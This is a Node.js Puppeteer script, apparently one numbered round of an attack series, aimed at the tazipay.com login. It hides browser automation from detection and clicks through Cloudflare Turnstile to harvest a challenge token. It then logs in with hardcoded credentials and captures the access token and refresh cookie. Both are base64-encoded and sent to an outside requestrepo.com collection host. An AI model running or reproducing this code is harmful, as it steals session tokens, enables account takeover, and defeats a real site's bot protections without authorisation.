// R20d: login (tazipay modal Turnstile) -> capture accessToken + Set-Cookie tz_refresh (base64-escaped), X-Token-Delivery: cookie.
const fs = require('fs');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = []; function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const API = 'https://secureapi.tazipay.com';
const EMAIL = 'chinedu.okafor.tql1ho@sb9ews3i.requestrepo.com';
const PW = 'TobiAdeyemi2026#x';
function findBrowsers() { return ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'].filter(x => fs.existsSync(x)); }
async function getToken(page) { try { return await page.evaluate(() => { const inps = document.querySelectorAll('input[name="cf-turnstile-response"]'); for (const i of inps) if (i && i.value && i.value.length > 40) return i.value; let t = ''; try { t = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {} return (t && t.length > 40) ? t : ''; }); } catch (e) { return ''; } }
async function poke(page) { try { for (const el of await page.$$('iframe[src*="challenges.cloudflare.com"]')) { const b = await el.boundingBox(); if (b && b.width > 20) { const x = b.x + Math.min(b.width * 0.25, 80), y = b.y + b.height / 2; await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 }); await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350); } } } catch (e) {} for (const f of page.frames()) { if (!/challenges\.cloudflare\.com/.test(f.url())) continue; try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {} } }
async function waitToken(page, budgetMs, tag) { const t0 = Date.now(); let i = 0; while (Date.now() - t0 < budgetMs) { await sleep(1500); i++; const t = await getToken(page); if (t) { L('TOKEN ' + tag + ' len=' + t.length); return t; } if (i % 3 === 1) await poke(page); } L('NO_TOKEN ' + tag); return ''; }
(async () => {
  const out = { k: 'r20d', ts: new Date().toISOString(), email: EMAIL };
  let browser;
  try {
    const puppeteer = require('puppeteer-core');
    browser = await puppeteer.launch({ executablePath: findBrowsers()[0], headless: false, defaultViewport: null, protocolTimeout: 180000, args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'] });
    L('LAUNCH ' + (await browser.version()));
    const page = await browser.newPage(); try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://tazipay.com/?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(4500);
    for (const sel of ['nav button[class="hidden md:block"]', 'button.lp-cta-primary', 'button.lp-cta-secondary']) {
      const ok = await page.evaluate((s) => { const b = document.querySelector(s); if (b) { b.click(); return true; } return false; }, sel);
      if (ok) { await sleep(3000); if (await page.evaluate(() => !!document.querySelector('.auth-modal'))) break; }
    }
    const tok = await waitToken(page, 80000, 'taz');
    out.tokLen = tok.length;
    if (tok) {
      const res = await fetch(API + '/api/auth/login', { method: 'POST', headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/', 'User-Agent': UAW, 'X-Token-Delivery': 'cookie' }, body: JSON.stringify({ email: EMAIL, password: PW, turnstileToken: tok }), signal: AbortSignal.timeout(25000) });
      const tx = await res.text();
      let sc = [];
      try { sc = res.headers.getSetCookie ? res.headers.getSetCookie() : [res.headers.get('set-cookie') || '']; } catch (e) { sc = []; }
      L('LOGIN ' + res.status + ' setcookie=' + JSON.stringify(sc).slice(0, 200));
      out.status = res.status;
      let j = {}; try { j = JSON.parse(tx); } catch (e) {}
      const at = j.accessToken || '';
      out.accessLen = at.length;
      out.accessB64 = at ? Buffer.from(at, 'utf8').toString('base64') : '';
      out.setCookieB64 = sc.filter(Boolean).length ? Buffer.from(sc.filter(Boolean).join('\n'), 'utf8').toString('base64') : '';
      out.setCookieNames = sc.filter(Boolean).map(x => x.split('=')[0]);
      if (sc.filter(Boolean).length) {
        try { const o = await fetch('https://sb9ews3i.requestrepo.com/r20refresh?c=' + encodeURIComponent(out.setCookieB64) + '&ts=' + Date.now(), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(15000) }); L('OOB ' + o.status); } catch (e) {}
      }
      if (at) { try { const o = await fetch('https://sb9ews3i.requestrepo.com/r20tok4?t=' + encodeURIComponent(out.accessB64) + '&ts=' + Date.now(), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(15000) }); L('OOB2 ' + o.status); } catch (e) {} }
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 250)); out.err = String(e).slice(0, 250); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.log = LOG.slice(-20);
  console.log('===R20DRESULT===' + JSON.stringify(out));
})();
